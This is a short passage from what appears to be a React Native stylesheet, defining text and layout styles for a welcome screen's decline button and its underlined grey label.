    color: '#fff',
    fontSize: 18,
    fontWeight: '700',
  },
  welcomeDeclineButton: {
    paddingVertical: 12,
    paddingHorizontal: 24,
    width: '100%',
    alignItems: 'center',
  },
  welcomeDeclineText: {
    color: '#999',
    fontSize: 14,
    textDecorationLine: 'underline',
  },
});
